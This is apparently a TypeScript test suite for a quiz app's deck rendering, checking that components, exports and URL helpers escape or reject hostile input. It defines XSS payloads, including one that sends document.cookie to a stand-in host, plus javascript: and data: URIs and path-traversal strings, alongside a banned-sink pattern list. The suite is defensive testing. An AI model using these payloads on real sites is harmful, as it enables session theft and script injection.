/**
 * Milestone 4 Pre-BYO Gate (Opus Round 4):
 * "A malicious community deck is the likeliest key thief. Render every deck
 * field as text, never HTML. Ship BYO last, after testing deck rendering against XSS."
 *
 * This suite combines:
 *   1. Static source audit across ALL `src/**\/*.{ts,tsx}` banning HTML/script injection sinks.
 *   2. Runtime React SSR rendering (`renderToStaticMarkup`) of `FormatCodeText` and
 *      `QuestionCard` (pre-submit + post-submit) fed hostile payloads in EVERY deck field.
 *   3. Runtime export & URL helper checks (`studyExports`, `shareCard`, `deckPack`,
 *      `poolQuality`, `communityUrl`).
 */
import assert from 'node:assert/strict';
import { readdirSync, readFileSync } from 'node:fs';
import { join } from 'node:path';
import test from 'node:test';
import React from 'react';
import { renderToStaticMarkup } from 'react-dom/server';

import { QuestionCard } from '../src/components/QuestionCard';
import { createInitialProgress } from '../src/engine/eloEngine';
import { computeExamReadinessPrediction } from '../src/engine/psychometrics';
import { buildDeckPackV1 } from '../src/engine/deckPack';
import { emptyMistakeStore } from '../src/engine/mistakeNotebook';
import { parseQuestionsJson } from '../src/engine/poolParser';
import type { PoolQuestion, RenderedQuestion, SubmissionFeedback } from '../src/types/quiz';
import {
  buildSameOriginPoolShareUrl,
  resolveSameOriginPoolUrl,
} from '../src/utils/communityUrl';
import { FormatCodeText } from '../src/utils/formatCodeText';
import { buildPoolQualityReportUrl, analyzePoolQuestions } from '../src/utils/poolQuality';
import { buildAbilityCardSvg } from '../src/utils/shareCard';
import { buildAnkiTsv, buildPrintableCheatSheetHtml } from '../src/utils/studyExports';

function walkSrcFiles(dir: string): string[] {
  const out: string[] = [];
  for (const entry of readdirSync(dir, { withFileTypes: true })) {
    const full = join(dir, entry.name);
    if (entry.isDirectory()) {
      out.push(...walkSrcFiles(full));
    } else if (entry.isFile() && /\.(ts|tsx)$/.test(entry.name)) {
      out.push(full);
    }
  }
  return out;
}

const HOSTILE_PAYLOADS = [
  '<script>window.__xss=1</script>',
  '<img src=x onerror=alert(1)>',
  '"><svg/onload=fetch("https://evil.test/?k="+document.cookie)>',
  'javascript:alert(1)',
  '</pre><script>alert(2)</script>',
  '<iframe src="javascript:alert(3)"></iframe>',
];

function assertNoRawHtmlInjection(markup: string, context: string): void {
  const lower = markup.toLowerCase();
  assert.equal(lower.includes('<script'), false, `${context}: raw <script tag found`);
  assert.equal(lower.includes('<img'), false, `${context}: raw <img tag found`);
  assert.equal(lower.includes('<iframe'), false, `${context}: raw <iframe tag found`);
  // Inspect every real HTML/SVG tag in the output:
  // 1. No href/src/xlink:href attribute may carry javascript: or data:text/html.
  // 2. Stripping quoted attribute values, no actual attribute NAME may be an on* event handler
  //    (other than the static print button's onclick="window.print()" in cheat sheet HTML).
  const tags = markup.match(/<[^>]+>/g) ?? [];
  for (const tag of tags) {
    assert.equal(
      /(?:^|\s)(?:href|src|xlink:href)\s*=\s*(?:"[^"]*(?:javascript|data:text\/html):[^"]*"|'[^']*(?:javascript|data:text\/html):[^']*'|[^\s>]*(?:javascript|data:text\/html):)/i.test(
        tag
      ),
      false,
      `${context}: unsafe URI inside tag: ${tag}`
    );
    const tagWithoutQuotedValues = tag.replace(/"[^"]*"|'[^']*'/g, '""');
    assert.equal(
      /\son(?:error|load|mouseover|focus|animationstart)\s*=/i.test(tagWithoutQuotedValues),
      false,
      `${context}: injected event handler attribute inside tag: ${tag}`
    );
  }
}

test('XSS Audit 1: static source scan finds zero HTML/JS injection sinks across src/', () => {
  const srcRoot = new URL('../src', import.meta.url).pathname.replace(/^\/([A-Za-z]:)/, '$1');
  const files = walkSrcFiles(srcRoot);
  assert.ok(files.length > 20, 'expected to scan src/ TypeScript files');

  const forbiddenPatterns: Array<{ name: string; re: RegExp }> = [
    { name: 'dangerouslySetInnerHTML', re: /\bdangerouslySetInnerHTML\b/ },
    { name: '.innerHTML', re: /\.innerHTML\b/ },
    { name: '.outerHTML', re: /\.outerHTML\b/ },
    { name: 'insertAdjacentHTML', re: /\binsertAdjacentHTML\b/ },
    { name: 'document.write', re: /\bdocument\.write\b/ },
    { name: 'createContextualFragment', re: /\bcreateContextualFragment\b/ },
    { name: 'eval()', re: /\beval\s*\(/ },
    { name: 'new Function', re: /\bnew\s+Function\s*\(/ },
  ];

  const findings: string[] = [];
  for (const file of files) {
    const content = readFileSync(file, 'utf8');
    for (const { name, re } of forbiddenPatterns) {
      if (re.test(content)) {
        findings.push(`${file}: ${name}`);
      }
    }
  }
  assert.deepEqual(findings, [], `Forbidden XSS sink(s) detected: ${findings.join(', ')}`);
});

test('XSS Audit 2: runtime React rendering of FormatCodeText and QuestionCard escapes every deck field', () => {
  const hostileQuestion: PoolQuestion = {
    id: 'xss-item-1',
    conceptId: 'xss-concept',
    topic: `Topic ${HOSTILE_PAYLOADS[0]}`,
    elo: 1300,
    isMultiSelect: false,
    question: `Stem with \`${HOSTILE_PAYLOADS[1]}\` and ${HOSTILE_PAYLOADS[0]}`,
    codeSnippet: `int main() { /* ${HOSTILE_PAYLOADS[4]} */ return 0; }`,
    options: [
      HOSTILE_PAYLOADS[0],
      HOSTILE_PAYLOADS[1],
      HOSTILE_PAYLOADS[2],
      HOSTILE_PAYLOADS[5],
    ],
    correctIndices: [0],
    explanation: `Expl ${HOSTILE_PAYLOADS[2]} and ${HOSTILE_PAYLOADS[1]}`,
    hint: `Hint ${HOSTILE_PAYLOADS[0]}`,
    optionExplanations: [
      `Opt0 ${HOSTILE_PAYLOADS[0]}`,
      `Opt1 ${HOSTILE_PAYLOADS[1]}`,
      `Opt2 ${HOSTILE_PAYLOADS[2]}`,
      `Opt3 ${HOSTILE_PAYLOADS[5]}`,
    ],
    glossary: {
      '<img src=x onerror=alert(1)>': HOSTILE_PAYLOADS[0],
      UB: HOSTILE_PAYLOADS[2],
    },
    mnemonic: `Memo ${HOSTILE_PAYLOADS[1]}`,
  };

  // Direct FormatCodeText SSR render
  const formattedHtml = renderToStaticMarkup(
    React.createElement(FormatCodeText, {
      text: `${HOSTILE_PAYLOADS.join(' ')} \`${HOSTILE_PAYLOADS[1]}\` UB`,
      glossary: hostileQuestion.glossary,
    })
  );
  assertNoRawHtmlInjection(formattedHtml, 'FormatCodeText');
  assert.ok(formattedHtml.includes('&lt;script&gt;'), 'payload should be escaped as visible text');

  const rendered: RenderedQuestion = {
    source: hostileQuestion,
    instanceKey: 'xss-inst-1',
    options: hostileQuestion.options,
    correctIndices: [0],
    optionExplanations: hostileQuestion.optionExplanations,
    optionOrder: [0, 1, 2, 3],
    isMultiSelect: false,
    deliveryMode: 'adaptive',
    retryId: null,
    selectionReason: HOSTILE_PAYLOADS[2],
    selectionReasonCode: 'zpd_match',
  };

  const feedback: SubmissionFeedback = {
    isCorrect: true,
    previousElo: 1200,
    newElo: 1220,
    eloDelta: 20,
    expectedScore: 0.5,
    retryScheduledIn: null,
  };

  // Pre-submit QuestionCard SSR render
  const preSubmitHtml = renderToStaticMarkup(
    React.createElement(QuestionCard, {
      rendered,
      questionNumber: 1,
      selectedIndices: [0],
      submitted: false,
      feedback: null,
      onSelectOption: () => {},
      onSubmit: () => {},
      onNext: () => {},
      onSkipFlag: () => {},
      lang: 'en',
      liveActiveSeconds: 12,
      onOptionHoverStart: () => {},
      onOptionHoverEnd: () => {},
      telemetry: null,
      onHintRevealed: () => {},
    })
  );
  assertNoRawHtmlInjection(preSubmitHtml, 'QuestionCard pre-submit');

  // Post-submit QuestionCard SSR render (exposes explanation, optionExplanations, glossary, mnemonic, redemption)
  const postSubmitHtml = renderToStaticMarkup(
    React.createElement(QuestionCard, {
      rendered,
      questionNumber: 1,
      selectedIndices: [0],
      submitted: true,
      feedback,
      onSelectOption: () => {},
      onSubmit: () => {},
      onNext: () => {},
      onSkipFlag: () => {},
      lang: 'en',
      liveActiveSeconds: 12,
      onOptionHoverStart: () => {},
      onOptionHoverEnd: () => {},
      telemetry: null,
      onHintRevealed: () => {},
      redemptionCallout: {
        priorMissedAtMs: Date.now() - 2 * 86_400_000,
        elapsed: { kind: 'days', count: 2 },
        wasConfidentlyWrong: false,
      },
    })
  );
  assertNoRawHtmlInjection(postSubmitHtml, 'QuestionCard post-submit');
  assert.ok(postSubmitHtml.includes('data-testid="post-answer-mnemonic"'));
  assert.ok(postSubmitHtml.includes('data-testid="redemption-callout"'));
});

test('XSS Audit 3: exports, SVG share card, DeckPack attribution URLs, and community links neutralize hostile payloads', () => {
  const hostileQuestion: PoolQuestion = {
    id: 'xss-exp-1',
    conceptId: 'xss-exp',
    topic: HOSTILE_PAYLOADS[0],
    elo: 1200,
    isMultiSelect: false,
    question: HOSTILE_PAYLOADS[1],
    codeSnippet: HOSTILE_PAYLOADS[4],
    options: [
      HOSTILE_PAYLOADS[0],
      HOSTILE_PAYLOADS[1],
      HOSTILE_PAYLOADS[2],
      HOSTILE_PAYLOADS[5],
    ],
    correctIndices: [0],
    explanation: HOSTILE_PAYLOADS[2],
    hint: HOSTILE_PAYLOADS[5],
    mnemonic: HOSTILE_PAYLOADS[1],
  };

  // Printable cheat sheet HTML
  const cheatHtml = buildPrintableCheatSheetHtml({
    title: HOSTILE_PAYLOADS[0],
    pool: [hostileQuestion],
    progress: createInitialProgress([hostileQuestion.topic]),
    mistakeStore: emptyMistakeStore(),
    chapterNotes: {
      [HOSTILE_PAYLOADS[1]]: [HOSTILE_PAYLOADS[2], HOSTILE_PAYLOADS[0]],
    },
    lang: 'en',
  });
  assertNoRawHtmlInjection(cheatHtml, 'buildPrintableCheatSheetHtml');

  // Anki TSV
  const tsv = buildAnkiTsv([hostileQuestion], { lang: 'en', includeHint: true });
  assertNoRawHtmlInjection(tsv, 'buildAnkiTsv');

  // SVG ability card
  const examNow = computeExamReadinessPrediction(
    [hostileQuestion],
    createInitialProgress([hostileQuestion.topic]),
    0
  );
  const svg = buildAbilityCardSvg({
    poolTitle: HOSTILE_PAYLOADS[2],
    examNow,
    chapters: [
      {
        topic: HOSTILE_PAYLOADS[0],
        totalQuestions: 2,
        seenQuestions: 2,
        totalConcepts: 1,
        seenConcepts: 1,
        masteredConcepts: 1,
        elo: 1300,
        masteryPct: 80,
        avgRetrievability: 0.9,
        minRetrievability: 0.9,
        needsStabilization: false,
        dueConceptCount: 0,
        tier: 'ready',
      },
    ],
    totalAnswered: 10,
    lang: 'en',
    shareUrl: `https://jayed.is-a.dev/elo-drill/${HOSTILE_PAYLOADS[2]}`,
  });
  assertNoRawHtmlInjection(svg, 'buildAbilityCardSvg');

  // DeckPack v1 strips javascript: / data: attribution URLs
  const hostilePackJson = JSON.stringify({
    format: 'elo-drill/deckpack',
    formatVersion: 1,
    deckId: '11111111-1111-4111-8111-111111111111',
    revision: 1,
    title: HOSTILE_PAYLOADS[0],
    languages: ['en'],
    shareable: true,
    license: 'CC-BY-4.0',
    attribution: [
      { name: 'Evil', url: 'javascript:alert(1)' },
      { name: 'DataUrl', url: 'data:text/html,<script>alert(1)</script>' },
      { name: 'Good', url: 'https://example.org/course' },
    ],
    origin: 'community',
    requires: [],
    ext: {},
    questions: [hostileQuestion],
  });
  const parsed = parseQuestionsJson(hostilePackJson);
  assert.equal(parsed.questions.length, 1);
  const attrs = parsed.deckPackMeta?.attribution ?? [];
  assert.equal(attrs[0]?.url, undefined, 'javascript: attribution URL must be stripped');
  assert.equal(attrs[1]?.url, undefined, 'data: attribution URL must be stripped');
  assert.equal(attrs[2]?.url, 'https://example.org/course');

  const rebuilt = buildDeckPackV1({
    title: HOSTILE_PAYLOADS[0],
    questions: [hostileQuestion],
    meta: { attribution: attrs, shareable: true, license: 'CC-BY-4.0', origin: 'community' },
  });
  assert.equal(rebuilt.attribution.every((a) => !a.url || /^https?:\/\//.test(a.url)), true);

  // Pool quality report link stays strictly on GitHub issues URL
  const reportUrl = buildPoolQualityReportUrl(
    HOSTILE_PAYLOADS[0],
    analyzePoolQuestions([hostileQuestion])
  );
  assert.ok(reportUrl.startsWith('https://github.com/Anas-Jayed/elo-drill/issues/new?'));
  assert.equal(reportUrl.includes('<script'), false);

  // Community pool URLs reject javascript:, data:, external hosts, and traversal
  assert.equal(resolveSameOriginPoolUrl('javascript:alert(1)', '/'), null);
  assert.equal(resolveSameOriginPoolUrl('data:text/html,<h1>x</h1>', '/'), null);
  assert.equal(resolveSameOriginPoolUrl('https://evil.test/pool.json', '/'), null);
  assert.equal(resolveSameOriginPoolUrl('//evil.test/pool.json', '/'), null);
  assert.equal(resolveSameOriginPoolUrl('../secret.json', '/'), null);
  assert.equal(buildSameOriginPoolShareUrl('../evil', 'https://jayed.is-a.dev/elo-drill/'), null);
  assert.equal(
    buildSameOriginPoolShareUrl('javascript:alert(1)', 'https://jayed.is-a.dev/elo-drill/'),
    null
  );
});
